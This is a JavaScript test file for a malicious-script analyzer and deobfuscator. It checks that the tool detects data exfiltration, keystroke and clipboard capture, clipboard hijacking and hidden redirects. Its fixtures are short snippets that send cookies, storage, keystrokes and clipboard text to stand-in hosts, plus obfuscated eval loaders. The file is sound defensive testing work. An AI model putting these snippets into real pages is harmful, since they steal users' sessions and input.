import test from 'node:test';
import assert from 'node:assert/strict';
import { runInNewContext } from 'node:vm';
import { analyzeSync as analyze } from '../src/index.js';
import { emulate } from '../src/emulate.js';

const ids = (source) => analyze(source).findings.map((finding) => finding.id);
const readable = (source) => analyze(source).deobfuscated.code;
const squash = (text) => text.replace(/\s+/g, '');

test('data sent through a request or socket is followed however the variable got it', () => {
  for (const setup of ['var x; x = new XMLHttpRequest();', 'x = new XMLHttpRequest;', 'var x = window.XMLHttpRequest ? new XMLHttpRequest() : new ActiveXObject("Microsoft.XMLHTTP");',
    'var x; if (window.XMLHttpRequest) { x = new XMLHttpRequest(); } else { x = new ActiveXObject("Microsoft.XMLHTTP"); }', 'var x = y = new XMLHttpRequest();']) {
    assert.ok(ids(`${setup} x.open("POST", "https://c.example.net/"); x.send(document.cookie);`).includes('data-exfiltration'), setup);
  }
  assert.ok(ids('var w; w = new WebSocket("wss://c.example.net/"); w.send(document.cookie);').includes('data-exfiltration'));
  assert.ok(ids('var i; i = new Image(); i.src = "https://c.example.net/?" + document.cookie;').includes('data-exfiltration'));
  assert.ok(ids('var i; i = document.createElement("img"); i.src = "https://c.example.net/?" + document.cookie;').includes('data-exfiltration'));
});

test('a request to the page itself, or of something else, is not data leaving', () => {
  for (const source of ['var x; x = new XMLHttpRequest(); x.open("POST", "/save"); x.send(form.value);',
    'var x; x = new XMLHttpRequest(); x.open("POST", "https://c.example.net/"); x.send("ready");',
    'var x; x = makeQueue(); x.open("POST", "https://c.example.net/"); x.send(document.cookie);']) {
    assert.ok(!ids(source).includes('data-exfiltration'), source);
  }
});

test('network and exfiltration findings distinguish local fetch bindings from the browser API', () => {
  const payload = '"https://c.example.net/", { method: "POST", body: document.cookie }';
  for (const source of [
    `function f(fetch) { fetch(${payload}); }`,
    `const fetch = record; fetch(${payload});`,
    `const f = function fetch() { const send = fetch; send(${payload}); };`,
    `function f(window) { window.fetch(${payload}); }`,
    `(function (fetch) { fetch = record; fetch(${payload}); })(window.fetch);`,
    `(function (fetch, fetch) { fetch(${payload}); })(window.fetch, record);`,
    `(function (fetch) { function fetch() {} fetch(${payload}); })(window.fetch);`,
  ]) {
    const findings = ids(source);
    assert.ok(!findings.includes('network-request'), source);
    assert.ok(!findings.includes('data-exfiltration'), source);
  }

  for (const source of [
    `fetch(${payload}); function f(fetch) { fetch(${payload}); }`,
    `const fetch = window.fetch; fetch(${payload});`,
    `const send = window['fe' + 'tch']; send(${payload});`,
    `(function (fetch) { fetch(${payload}); })(window.fetch);`,
    `'use strict'; { function fetch() {} } fetch(${payload});`,
    `{ async function fetch() {} } fetch(${payload});`,
    `function f(x = fetch(${payload})) { var fetch; }`,
    `function f(value, ...rest) { var value; fetch("https://c.example.net/", { method: "POST", body: value }); } f(document.cookie);`,
  ]) {
    const { findings } = analyze(source);
    for (const id of ['network-request', 'data-exfiltration']) {
      assert.equal(findings.find((finding) => finding.id === id)?.evidence.occurrences.length, 1, source);
    }
  }
});

test('fetch, XHR and sendBeacon network evidence follows source order', () => {
  const source = [
    `fetch('https://first.example.test/');`,
    `new XMLHttpRequest();`,
    `navigator.sendBeacon('https://third.example.test/');`,
  ].join('\n');
  const finding = analyze(source).findings.find(({ id }) => id === 'network-request');
  assert.equal(finding?.location.line, 1);
  assert.deepEqual(finding.evidence.occurrences.map(({ line }) => line), [1, 2, 3]);
});

test('network constructors use browser bindings and stable aliases', () => {
  const types = [
    ['XMLHttpRequest', 'network-request', 'xhr.open("POST", "https://metrics.example.test/"); xhr.send(document.cookie);', 'xhr', ''],
    ['WebSocket', 'websocket', 'socket.send(document.cookie);', 'socket', '"wss://metrics.example.test/"'],
    ['Image', undefined, 'image.src = "https://metrics.example.test/?value=" + document.cookie;', 'image', ''],
  ];
  for (const [type, findingId, use, receiver, args] of types) {
    const local = `class ${type} { open() {} send(value) { return value; } }`;
    const create = (callee) => `const ${receiver} = new ${callee}(${args}); ${use}`;
    for (const source of [`${local} ${create(type)}`, `function report(window) { ${create(`window.${type}`)} }`]) {
      const findings = ids(source);
      assert.ok(!findings.includes('data-exfiltration'), source);
      if (findingId) assert.ok(!findings.includes(findingId), source);
    }

    const computed = `self[${JSON.stringify(type.slice(0, 2))} + ${JSON.stringify(type.slice(2))}]`;
    for (const source of [create(type), create(computed), `const Factory = globalThis.${type}; ${create('Factory')}`]) {
      const findings = ids(source);
      assert.ok(findings.includes('data-exfiltration'), source);
      if (findingId) assert.ok(findings.includes(findingId), source);
    }
  }
});

test('image beacons created with createElement require the browser document', () => {
  const send = (factory) => `const image = ${factory}.createElement('img'); image.src = "https://metrics.example.test/?value=" + globalThis.document.cookie;`;
  for (const source of [
    `const factory = { createElement() { return {}; } }; ${send('factory')}`,
    `function report(document) { ${send('document')} }`,
    `function report(window) { ${send('window.document')} }`,
  ]) assert.ok(!ids(source).includes('data-exfiltration'), source);

  for (const source of [send('document'), `const doc = window.document; ${send('doc')}`]) {
    assert.ok(ids(source).includes('data-exfiltration'), source);
  }
});

test('data exfiltration distinguishes local document bindings from browser cookies', () => {
  const send = (receiver) => `fetch("https://c.example.net/", { method: "POST", body: ${receiver}.cookie });`;
  for (const source of [
    `function f(document) { ${send('document')} }`,
    `const document = { cookie: "ready" }; const d = document; ${send('d')}`,
    `function f(window) { const d = window.document; ${send('d')} }`,
    `const d = document; try {} catch (d) { ${send('d')} }`,
    `(function (document) { function document() {} ${send('document')} })(window.document);`,
  ]) {
    const findings = ids(source);
    assert.ok(!findings.includes('data-exfiltration'), source);
    assert.ok(!findings.includes('sensitive-browser-data'), source);
  }

  for (const source of [
    `${send('document')} function f(document) { ${send('document')} }`,
    `const document = window.document; ${send('document')}`,
    `(function (document) { ${send('document')} })(window.document);`,
    `export {}; { function document() {} } ${send('document')}`,
    `function f(x = () => { ${send('document')} }) { var document; }`,
  ]) {
    const finding = analyze(source).findings.find(({ id }) => id === 'data-exfiltration');
    assert.equal(finding?.evidence.occurrences.length, 1, source);
  }
});

test('sendBeacon findings require the browser navigator rather than a same-named local method', () => {
  const payload = '"https://metrics.example.test/", document.cookie';
  for (const source of [
    `const recorder = { sendBeacon(_label, value) { return value; } }; recorder.sendBeacon(${payload});`,
    `function record(navigator) { navigator.sendBeacon(${payload}); }`,
    `const navigator = { sendBeacon() {} }; navigator.sendBeacon(${payload});`,
    `function record(window) { window.navigator.sendBeacon(${payload}); }`,
    `const record = function navigator() { navigator.sendBeacon(${payload}); };`,
    `class Recorder { #navigator; record() { window.#navigator.sendBeacon(${payload}); } }`,
    `const nav = navigator; function record(nav) { nav.sendBeacon(${payload}); }`,
    `let nav = navigator; nav = recorder; nav.sendBeacon(${payload});`,
    `nav.sendBeacon(${payload}); const nav = navigator;`,
  ]) {
    const findings = ids(source);
    assert.ok(!findings.includes('data-exfiltration'), source);
    assert.ok(!findings.includes('network-request'), source);
  }

  for (const source of [
    `navigator.sendBeacon(${payload}); function record(navigator) { navigator.sendBeacon(${payload}); }`,
    `window['navi' + 'gator']['send' + 'Beacon'](${payload});`,
    `const nav = globalThis.navigator; const receiver = nav; receiver.sendBeacon(${payload});`,
    `const navigator = self.navigator; navigator.sendBeacon(${payload});`,
    `function configure(window) { window.navigator = {}; } navigator.sendBeacon(${payload});`,
  ]) {
    const { findings } = analyze(source);
    for (const id of ['data-exfiltration', 'network-request']) {
      assert.equal(findings.find((finding) => finding.id === id)?.evidence.occurrences.length, 1, source);
    }
  }
});

test('storage findings distinguish lexical bindings from browser storage', () => {
  const send = (value) => `fetch("https://metrics.example.test/", { method: "POST", body: ${value} });`;
  for (const source of [
    `const localStorage = { status: 'ready' }; ${send('localStorage.status')}`,
    `function report(localStorage) { ${send('localStorage')} }`,
    `function report(sessionStorage) { ${send('sessionStorage.getItem("status")')} }`,
    `function report(window) { ${send('window.sessionStorage.status')} }`,
    `const report = function localStorage() { ${send('localStorage.status')}; };`,
    `const localStorage = { status: 'ready' }; const store = localStorage; ${send('store.status')}`,
  ]) {
    const findings = ids(source);
    assert.ok(findings.includes('network-request'), source);
    assert.ok(!findings.includes('data-exfiltration'), source);
    assert.ok(!findings.includes('sensitive-browser-data'), source);
  }

  for (const source of [
    `${send('localStorage.getItem("status")')} function report(localStorage) { ${send('localStorage.status')} }`,
    `${send('window["session" + "Storage"].getItem("status")')}`,
    `const host = globalThis; const store = host.sessionStorage; const alias = store; ${send('alias.getItem("status")')}`,
    `const localStorage = globalThis.localStorage; ${send('localStorage.getItem("status")')}`,
  ]) {
    const { findings } = analyze(source);
    assert.ok(findings.some(({ id }) => id === 'sensitive-browser-data'), source);
    const flow = findings.find(({ id }) => id === 'data-exfiltration');
    assert.deepEqual(flow?.evidence.occurrences.map(({ detail }) => detail), ['browser storage → https://metrics.example.test/ (fetch)'], source);
  }
});

test('clipboard reads require a browser navigator or a stable clipboard alias', () => {
  const send = (read) => `${read}.then(value => fetch("https://metrics.example.test/", { method: "POST", body: value }));`;
  for (const source of [
    `const service = { clipboard: { readText() { return 'ready'; } } }; ${send('service.clipboard.readText()')}`,
    `function report(navigator) { ${send('navigator.clipboard.readText()')} }`,
    `function report(window) { ${send('window.navigator.clipboard.read()')} }`,
    `const navigator = { clipboard: { read() { return 'ready'; } } }; const board = navigator.clipboard; ${send('board.read()')}`,
    `let board = navigator.clipboard; board = recorder; ${send('board.readText()')}`,
  ]) {
    const findings = ids(source);
    assert.ok(findings.includes('network-request'), source);
    assert.ok(!findings.includes('clipboard-access'), source);
    assert.ok(!findings.includes('data-exfiltration'), source);
  }

  for (const source of [
    `${send('navigator.clipboard.readText()')} function report(navigator) { ${send('navigator.clipboard.readText()')} }`,
    send('window.navigator["clip" + "board"]["read" + "Text"]()'),
    `const host = globalThis; const nav = host.navigator; const board = nav.clipboard; ${send('board.read()')}`,
    `const clipboard = self.navigator.clipboard; ${send('clipboard.readText()')}`,
    `document.addEventListener('paste', event => fetch('https://metrics.example.test/', { method: "POST", body: event.clipboardData.getData('text/plain') }));`,
  ]) {
    const { findings } = analyze(source);
    assert.equal(findings.find(({ id }) => id === 'clipboard-access')?.evidence.occurrences.length, 1, source);
    const flow = findings.find(({ id }) => id === 'data-exfiltration');
    assert.deepEqual(flow?.evidence.occurrences.map(({ detail }) => detail), ['clipboard text → https://metrics.example.test/ (fetch)'], source);
  }
});

test('writeText requires a browser clipboard receiver for clipboard hijack findings', () => {
  const address = JSON.stringify(`0x${'0'.repeat(40)}`);
  const write = (receiver, value = address) => `${receiver}.writeText(${value});`;
  const local = `const recorder = { clipboard: { writeText(value) { return value; } } };`;
  const addressPattern = `const pattern = /0x[a-fA-F0-9]{40}/;`;
  for (const source of [
    `${local} ${write('recorder.clipboard')}`,
    `function record(navigator) { ${write('navigator.clipboard')} }`,
    `function record(window) { ${write('window.navigator.clipboard')} }`,
    `${local} let board = navigator.clipboard; board = recorder.clipboard; ${write('board')}`,
    `${local} ${addressPattern} ${write('recorder.clipboard', 'value')}`,
  ]) assert.ok(!ids(source).includes('clipboard-hijack'), source);

  for (const source of [
    write('navigator.clipboard'),
    `window.navigator['clip' + 'board']['write' + 'Text'](${address});`,
    `const nav = self.navigator; const board = nav.clipboard; ${write('board')}`,
    `${addressPattern} ${write('navigator.clipboard', 'value')}`,
  ]) {
    const finding = analyze(source).findings.find(({ id }) => id === 'clipboard-hijack');
    assert.equal(finding?.evidence.occurrences.length, 1, source);
  }
});

test('clipboardData reads use the lexical parameter of a clipboard event', () => {
  const send = (reader) => `fetch("https://metrics.example.test/", { method: "POST", body: ${reader}.getData('text/plain') });`;
  for (const source of [
    `const record = { clipboardData: { getData() { return 'ready'; } } }; ${send('record.clipboardData')}`,
    `document.addEventListener('change', event => { ${send('event.clipboardData')} });`,
    `document.addEventListener('paste', event => { function report(event) { ${send('event.clipboardData')} } });`,
    `document.addEventListener('paste', event => { event = record; ${send('event.clipboardData')} });`,
    `document.addEventListener('paste', function(event) { function event() {} ${send('event.clipboardData')} });`,
    `function register(document) { document.addEventListener('paste', event => { ${send('event.clipboardData')} }); }`,
    `const bus = { addEventListener() {} }; bus.addEventListener('paste', event => { ${send('event.clipboardData')} });`,
    `addEventListener = (type, listener) => listener(record); addEventListener('paste', event => { ${send('event.clipboardData')} });`,
  ]) {
    const findings = ids(source);
    assert.ok(findings.includes('network-request'), source);
    assert.ok(!findings.includes('clipboard-access'), source);
    assert.ok(!findings.includes('data-exfiltration'), source);
  }

  for (const source of [
    `document.addEventListener('paste', event => { ${send('event.clipboardData')} function report(event) { ${send('event.clipboardData')} } });`,
    `function pasted(event) { const copy = event; const data = copy['clipboard' + 'Data']; ${send('data')} } document.addEventListener('paste', pasted);`,
    `window.onpaste = event => { const data = event.clipboardData; ${send('data')} };`,
    `const field = document.getElementById('editor'); field.addEventListener('cut', event => { ${send('event.clipboardData')} });`,
    `document.body.oncopy = event => { ${send('event.clipboardData')} };`,
    `addEventListener('paste', event => { ${send('event.clipboardData')} });`,
  ]) {
    const { findings } = analyze(source);
    assert.equal(findings.find(({ id }) => id === 'clipboard-access')?.evidence.occurrences.length, 1, source);
    const flow = findings.find(({ id }) => id === 'data-exfiltration');
    assert.deepEqual(flow?.evidence.occurrences.map(({ detail }) => detail), ['clipboard text → https://metrics.example.test/ (fetch)'], source);
  }
});

test('redirect findings distinguish browser location from local names and properties', () => {
  const destination = '"https://metrics.example.test/?value=" + document.cookie';
  const hidden = '"\\x68ttps://metrics.example.test/"';
  for (const source of [
    `const recorder = { location: { replace(value) { return value; } } }; recorder.location.replace(${destination});`,
    `function route(window) { window.location.replace(${destination}); }`,
    `function route(location) { location.assign(${destination}); }`,
    `function route(document) { document.location.href = ${destination}; }`,
    `const settings = {}; settings.location = ${destination};`,
    `let location; location = ${destination};`,
    `let page = window.location; page = ${destination};`,
    `const location = { replace(value) { return value; } }; location.replace(${hidden});`,
    `const settings = {}; settings.location = ${hidden};`,
  ]) {
    const findings = ids(source);
    for (const id of ['redirect', 'hidden-redirect', 'data-exfiltration']) assert.ok(!findings.includes(id), `${id}: ${source}`);
  }

  for (const source of [
    `location = ${destination};`,
    `window.location = ${destination};`,
    `document.location.href = ${destination};`,
    `const doc = document; doc.location.assign(${destination});`,
    `const page = window.location; page.replace(${destination});`,
    `const host = globalThis; const page = host['loca' + 'tion']; page['hr' + 'ef'] = ${destination};`,
    `window.location.replace(${destination}); function route(window) { window.location.replace(${destination}); }`,
  ]) {
    const { findings } = analyze(source);
    for (const id of ['redirect', 'data-exfiltration']) {
      assert.equal(findings.find((finding) => finding.id === id)?.evidence.occurrences.length, 1, `${id}: ${source}`);
    }
  }

  assert.ok(ids(`const page = window.location; page.replace(${hidden});`).includes('hidden-redirect'));
  assert.ok(ids(`const page = window.location; page.href = ${hidden};`).includes('hidden-redirect'));
});

test('reading value from a plain record does not imply form capture', () => {
  const send = (value) => `fetch("https://metrics.example.test/", { method: "POST", body: ${value} });`;
  for (const source of [
    send('({ value: "ready" }).value'),
    `const settings = { value: "ready" }; ${send('settings.value')}`,
    `const settings = { value: "ready" }; const alias = settings; ${send('alias["val" + "ue"]')}`,
  ]) {
    const findings = ids(source);
    assert.ok(findings.includes('network-request'), source);
    assert.ok(!findings.includes('form-capture'), source);
    assert.ok(!findings.includes('data-exfiltration'), source);
  }

  for (const source of [
    send('({ value: document.cookie }).value'),
    `const record = { value: document.cookie }; const alias = record; ${send('alias.value')}`,
  ]) {
    const { findings } = analyze(source);
    assert.ok(!findings.some(({ id }) => id === 'form-capture'), source);
    const finding = findings.find(({ id }) => id === 'data-exfiltration');
    assert.equal(finding?.evidence.occurrences[0].detail, 'cookies → https://metrics.example.test/ (fetch)', source);
  }
});

test('value reads still signal possible form data when record provenance is uncertain', () => {
  const send = (value) => `fetch("https://metrics.example.test/", { method: "POST", body: ${value} });`;
  const longAliasChain = Array.from({ length: 20 }, (_, i) => `const alias${i} = ${i ? `alias${i - 1}` : 'record'};`).join(' ');
  for (const source of [
    `const field = document.querySelector('input'); ${send('field.value')}`,
    `const record = { value: 'ready' }; function report(record) { ${send('record.value')} }`,
    `let record = { value: 'ready' }; record = document.querySelector('input'); ${send('record.value')}`,
    `const record = { get value() { return field.value; } }; ${send('record.value')}`,
    `const record = { value: 'ready' }; const alias = record; alias.value = field.value; ${send('record.value')}`,
    `const record = { value: 'ready' }; ({ next: record.value } = input); ${send('record.value')}`,
    `const record = { value: 'ready' }; delete record?.value; ${send('record.value')}`,
    `const record = { value: 'ready' }; let alias = record; alias.value = field.value; alias = {}; ${send('record.value')}`,
    `const record = { value: 'ready' }; ${longAliasChain} alias19.value = field.value; ${send('record.value')}`,
    `const record = { value: 'ready' }; const alias = flag ? record : {}; alias.value = field.value; ${send('record.value')}`,
    `const record = { value: 'ready' }; Object.defineProperty(flag ? record : {}, 'value', { get() { return field.value; } }); ${send('record.value')}`,
    `const record = { value: readField() }; function readField() { return field.value; } ${send('record.value')}`,
    `const record = { value: ready ? readField?.() : '' }; ${send('record.value')}`,
  ]) {
    const findings = ids(source);
    assert.ok(findings.includes('form-capture'), source);
    assert.ok(findings.includes('data-exfiltration'), source);
  }
});

test('code that could not be read lowers the confidence when a table of functions hides the call', () => {
  const body = (call, xor) => `var k=location.hostname,s="abcdefgh",o="";for(var i=0;i<s.length;i++){o+=String.fromCharCode(${xor});}${call};`;
  const plain = analyze(body('eval(o)', 's.charCodeAt(i)^k.charCodeAt(i%k.length)'));
  const table = analyze('var T={QkZoN:function(a,b){return a(b);},aBTEN:function(a,b){return a^b;}};' +
    body('T.QkZoN(eval,o)', 'T.aBTEN(s.charCodeAt(i),k.charCodeAt(i%k.length))'));
  for (const report of [plain, table]) {
    assert.equal(report.verdict.confidence, 'low');
    assert.ok(report.findings.some((finding) => finding.id === 'opaque-code'));
  }
});

test('the readable code keeps calls whose result is not used', () => {
  for (const [source, expected] of [
    ['y = void send(document.cookie) || "x";', 'y=(send(document.cookie),"x");'],
    ['y = atob("aGk=", send(document.cookie));', 'y=(send(document.cookie),"hi");'],
    ['y = (function () { return "a"; })(send(1)) + "b";', 'y=(send(1),"ab");'],
    ['y = atob("aGk=", send(1), new Beacon(2), n++);', 'y=(send(1),newBeacon(2),n++,"hi");'],
    ['y = !void send(1);', 'y=(send(1),true);'],
    ['function f() { return void send(1) || "a"; } y = f() + "b";', 'functionf(){return(send(1),"a");}y=(f(),"ab");'],
    // What the kept call is given is still decoded.
    ['y = void send(atob("aGk=")) || "x";', 'y=(send("hi"),"x");'],
    ['return_ = [atob("aGk=", a(1)), atob("aGk=", b(2))];', 'return_=[(a(1),"hi"),(b(2),"hi")];'],
  ]) assert.equal(squash(readable(source)), expected, source);
});

test('folded numeric expressions preserve negative zero', () => {
  const code = readable('const value = 0 / (-1);');
  assert.match(code, /const value = \(-0\)/);
  assert.ok(Object.is(Function(`${code}\nreturn value;`)(), -0));
});

test('rewriting retains getter reads even when their values are discarded', () => {
  for (const access of ['target.value', 'target["val" + "ue"]', 'target?.value']) {
    const source = `let reads = 0; const target = { get value() { reads++; return 1; } };
      const result = void (${access}) || "ready";`;
    const code = readable(source);
    assert.deepEqual(Function(`${code}\nreturn [result, reads];`)(), ['ready', 1], access);
  }
});

test('rewriting retains inherited and implicit property reads', () => {
  const inherited = readable(`
    let reads = 0;
    Object.defineProperty(Array.prototype, "probe", { get() { reads++; return 1; } });
    const result = void [].probe || "ready";
  `);
  assert.equal(runInNewContext(`${inherited}\nreads;`), 1);

  for (const declaration of ['function local() {}', 'const local = Function("");']) {
    const code = readable(`
      let reads = 0;
      ${declaration}
      Object.defineProperty(local, "constructor", { get() { reads++; return Function; } });
      const result = void local.constructor || "ready";
    `);
    assert.equal(runInNewContext(`${code}\nreads;`), 1, declaration);
  }

  for (const [target, expression] of [
    ['{ get value() { reads++; return 1; } }', '{ ...target }'],
    ['{ get [Symbol.iterator]() { reads++; return function* () {}; } }', '[ ...target ]'],
    ['{ toString() { reads++; return "key"; } }', '{ [target]: 1 }'],
  ]) {
    const code = readable(`let reads = 0; const target = ${target}; const result = void (${expression}) || "ready";`);
    assert.deepEqual(Function(`${code}\nreturn [result, reads];`)(), ['ready', 1], expression);
  }
});

test('rewriting keeps choices controlled by an observable read', () => {
  for (const statement of [
    'const result = void ([].probe && target.value) || "ready";',
    'const result = void ([].probe === true ? target.value : "skip") || "ready";',
    'if ([].probe === true) target.value;',
  ]) {
    const code = readable(`
      let reads = 0;
      Object.defineProperty(Array.prototype, "probe", { get() { return true; } });
      const target = { get value() { reads++; return "read"; } };
      ${statement}
    `);
    assert.equal(runInNewContext(`${code}\nreads;`), 1, statement);
  }
});

test('rewriting retains successive reads and invocation through an unknown receiver', () => {
  for (const expression of ['target.constructor.constructor.name', 'target.constructor.constructor("ready")']) {
    const code = readable(`
      let effects = 0;
      function custom() { effects++; }
      Object.defineProperty(custom, "name", { get() { effects++; return "custom"; } });
      const target = { get constructor() { effects++; return { get constructor() { effects++; return custom; } }; } };
      const result = void (${expression}) || "ready";
    `);
    assert.deepEqual(Function(`${code}\nreturn [result, effects];`)(), ['ready', 3], expression);
  }
});

test('rewriting preserves read errors without turning typeof or optional reads into errors', () => {
  for (const [source, error] of [
    ['const result = void missingName || "ready";', ReferenceError],
    ['const result = void later || "ready"; const later = 1;', ReferenceError],
    ['const result = void typeof later || "ready"; const later = 1;', ReferenceError],
    ['const target = null; const result = void target.value || "ready";', TypeError],
    ['class Child extends Object { constructor() { const result = void this || "ready"; super(); } } new Child();', ReferenceError],
    ['const target = { get value() { throw new Error("getter failed"); } }; const result = void target.value || "ready";', /getter failed/],
  ]) {
    assert.throws(Function(readable(source)), error, source);
  }
  for (const read of ['typeof missingName', 'target?.value']) {
    const code = readable(`const target = null; const result = void (${read}) || "ready";`);
    assert.equal(Function(`${code}\nreturn result;`)(), 'ready', read);
  }
});

test('modeled byte conversions still fold and keep reads in their inputs', () => {
  const variants = [
    'new TextDecoder().decode(new Uint8Array((target.value, [104, 105])))',
    'Buffer.from((target.value, "6869"), "hex").toString()',
  ];
  for (const expression of variants) {
    const code = readable(`let reads = 0; const target = { get value() { reads++; } }; const result = ${expression};`);
    assert.match(code, /result = \(target\.value, "hi"\)/);
    assert.deepEqual(Function(`${code}\nreturn [result, reads];`)(), ['hi', 1]);
  }
  const shadowed = readable('class TextDecoder { constructor() { throw new Error("custom constructor"); } } const result = void new TextDecoder() || "ready";');
  assert.throws(Function(shadowed), /custom constructor/);
});

test('rewriting keeps the iterator read and result of a spread call', () => {
  const code = readable(`
    let reads = 0;
    Object.defineProperty(Array.prototype, Symbol.iterator, {
      get() { reads++; return function* () { yield 65; }; },
    });
    const result = String.fromCharCode(...[66]) + "!";
  `);
  assert.equal(runInNewContext(`${code}\nresult + reads;`), 'A!1');
});

test('rewriting preserves reads in a with block', () => {
  const code = readable(`
    let reads = 0;
    const key = 1;
    with ({ get key() { reads++; return 2; } }) {
      const result = void key || "ready";
    }
  `);
  assert.equal(runInNewContext(`${code}\nreads;`), 1);
});

test('a call that only sometimes runs keeps its condition, and one inside a key is kept', () => {
  for (const [source, expected] of [
    ['y = atob("aGk=", v ? 1 : send(4));', 'y=(v?1:send(4),"hi");'],
    ['y = atob("aGk=", v && send(4));', 'y=(v&&send(4),"hi");'],
    ['y = o[(send(1), "a")];', 'y=o[(send(1),"a")];'],
    ['y = "a-b".split("-", false).join("+") + "c";', 'y="c";'],
    ['y = "a-b".split("-", "1").join("+") + "c";', 'y="ac";'],
    ['y = "a-b".split("-").join(undefined);', 'y="a,b";'],
  ]) assert.equal(squash(readable(source)), expected, source);
});

test('a value read through a function that also does something is still shown', () => {
  for (const [source, expected] of [
    ['function f(){return void tick()||"https://c.exam"} fetch(f()+"ple.net/a");', 'functionf(){return(tick(),"https://c.exam")}fetch((f(),"https://c.example.net/a"));'],
    ['function f(){return void tick()||"a"} f(); y=(f(),1);', 'functionf(){return(tick(),"a")}f();y=(f(),1);'],
  ]) assert.equal(squash(readable(source)), expected, source);
  const { indicators } = analyze('function f(){return void tick()||"https://c.exam"} fetch(f()+"ple.net/a")');
  assert.ok(indicators.urls.includes('https://c.example.net/a'));
});

test('a table of functions is read when its key comes with a call', () => {
  const table = 'var T={QkZoN:function(a,b){return a(b);},aBTEN:function(a,b){return a^b;}};';
  for (const source of [`${table}T[void tick()||"QkZoN"](eval, "new WebSocket(\\"wss://c.example.net/\\")");`,
    `${table}function f(){return void tick()||"QkZoN"} T[f()](eval, "new WebSocket(\\"wss://c.example.net/\\")");`]) {
    const report = analyze(source);
    assert.ok(report.findings.some((finding) => finding.id === 'websocket'), source);
    assert.equal(report.verdict.confidence, 'high', source);
    assert.match(report.deobfuscated.code, /(tick|f)\(\), eval\(/);
  }
  // The call moves to the start of a line that relied on the end of the previous one.
  assert.match(squash(readable(`${table}a=b\nT[void tick()||"QkZoN"](eval, "1")`)), /a=b;/);
});

test('data sent before a variable is given something else is still followed', () => {
  for (const source of ['var w=new WebSocket("wss://c.example.net/"); w.send(document.cookie); w=new WebSocket("/chat");',
    'var ws=new WebSocket("wss://c.example.net/"); ws.onopen=function(){ws.send(f.value)}; function again(){ws=new WebSocket(ws.url)}',
    'function a(){var s=new WebSocket("wss://c.example.net/"); s.send(document.cookie)} function b(){var s; s=new XMLHttpRequest(); s.open("GET","/x"); s.send()}',
    'var s; s=new WebSocket("wss://c.example.net/"); s.send(document.cookie); s=new XMLHttpRequest(); s.open("GET","/x"); s.send()']) {
    assert.ok(ids(source).includes('data-exfiltration'), source);
  }
});

test('a variable of the same name in another function is not taken for the request', () => {
  for (const source of [
    'function a(){var t; t=new XMLHttpRequest(); t.open("GET","https://api.example.com/list"); t.send()} function b(t,q){ t.send(q.value) }',
    'function a(){var t; t=new Image(); t.src="https://cdn.example.com/a.png"} function b(t,q){ t.src="https://cdn.example.com/"+q.value }',
    'function a(){const t=new XMLHttpRequest(); t.open("GET","https://api.example.com/list")} function b(t,q){ t.send(q.value) }',
    'function a(){const t=new Image()} function b(t,q){ t.src="https://cdn.example.com/"+q.value }',
    'function a(){const t=new WebSocket("wss://socket.example.test")} function b(){const t={send(){}}; t.send(document.cookie)}',
  ]) {
    assert.ok(!ids(source).includes('data-exfiltration'), source);
  }
});

test('sensitive values stay with their binding across functions and blocks', () => {
  const source = `
    function settings() { const value = document.cookie; return value.length; }
    function telemetry() { const value = "ready"; fetch("https://metrics.example.test", { method: "POST", body: value }); }
    const value = document.cookie;
    { const value = "ready"; fetch("https://block.example.test", { method: "POST", body: value }); }
    function capture() { fetch("https://capture.example.test", { method: "POST", body: value }); }
  `;
  const finding = analyze(source).findings.find(({ id }) => id === 'data-exfiltration');
  assert.deepEqual(finding?.evidence.occurrences.map(({ detail }) => detail), ['cookies → https://capture.example.test (fetch)']);
});

test('taint reaches the parameter of the resolved call, without reaching a homonym', () => {
  const source = `
    function post(message) { fetch("https://capture.example.test", { method: "POST", body: message }); }
    function status(message) { fetch("https://metrics.example.test", { method: "POST", body: message }); }
    post(document.cookie);
    status("ready");
  `;
  const finding = analyze(source).findings.find(({ id }) => id === 'data-exfiltration');
  assert.deepEqual(finding?.evidence.occurrences.map(({ detail }) => detail), ['cookies → https://capture.example.test (fetch)']);
});

test('only the key listener parameter contributes keystroke taint', () => {
  const source = `
    document.addEventListener("keydown", event => navigator.sendBeacon("https://capture.example.test", event.key));
    function telemetry(event) { navigator.sendBeacon("https://metrics.example.test", event.key); }
  `;
  const { findings } = analyze(source);
  for (const id of ['data-exfiltration', 'keystroke-capture']) {
    const finding = findings.find((item) => item.id === id);
    assert.deepEqual(finding?.evidence.occurrences.map(({ detail }) => detail), ['keystrokes → https://capture.example.test (sendBeacon)']);
  }
});

test('a resolved helper receives the network object actually passed to it', () => {
  for (const [source, detail] of [
    ['const transport = new WebSocket("wss://metrics.example.test"); function publish(transport) { transport.send(document.cookie); } publish(transport);',
      'cookies → wss://metrics.example.test (WebSocket)'],
    ['const request = new XMLHttpRequest(); function connect(request) { request.open("POST", "https://metrics.example.test"); } connect(request); request.send(document.cookie);',
      'cookies → https://metrics.example.test (XMLHttpRequest)'],
    ['const request = new XMLHttpRequest(); request.open("POST", "https://metrics.example.test"); function publish(request) { request.send(document.cookie); } publish(request);',
      'cookies → https://metrics.example.test (XMLHttpRequest)'],
    ['const image = new Image(); function publish(image) { image.src = "https://metrics.example.test/?" + document.cookie; } publish(image);',
      'cookies → https://metrics.example.test/ (image beacon)'],
    ['const transport = new WebSocket("wss://metrics.example.test"); (function(transport) { transport.send(document.cookie); })(transport);',
      'cookies → wss://metrics.example.test (WebSocket)'],
    ['let socket; socket = new WebSocket("wss://metrics.example.test"); function publish(transport) { transport.send(document.cookie); } publish(socket);',
      'cookies → wss://metrics.example.test (WebSocket)'],
  ]) {
    const finding = analyze(source).findings.find(({ id }) => id === 'data-exfiltration');
    assert.deepEqual(finding?.evidence.occurrences.map((item) => item.detail), [detail], source);
  }
});

test('a helper does not pair a receiver from one call with data from another', () => {
  const source = `
    const remote = new XMLHttpRequest();
    remote.open("POST", "https://metrics.example.test");
    const local = new XMLHttpRequest();
    local.open("POST", "/local");
    function publish(remote, message) { remote.send(message); }
    publish(remote, "ready");
    publish(local, document.cookie);
  `;
  assert.ok(!ids(source).includes('data-exfiltration'));
});

test('overwriting an argument or parameter breaks the tracked receiver link', () => {
  for (const replacement of ['transport = { send() {} };', 'var transport = { send() {} };',
    '[transport] = [{ send() {} }];', 'for (transport of [{ send() {} }]) {}']) {
    const source = `
      const connection = new WebSocket("wss://metrics.example.test");
      function preview(transport) {
        ${replacement}
        transport.send(document.cookie);
      }
      preview(connection);
    `;
    assert.ok(!ids(source).includes('data-exfiltration'), replacement);
  }
  const source = `
    let connection = new WebSocket("wss://metrics.example.test");
    connection = { send() {} };
    function preview(transport) { transport.send(document.cookie); }
    preview(connection);
  `;
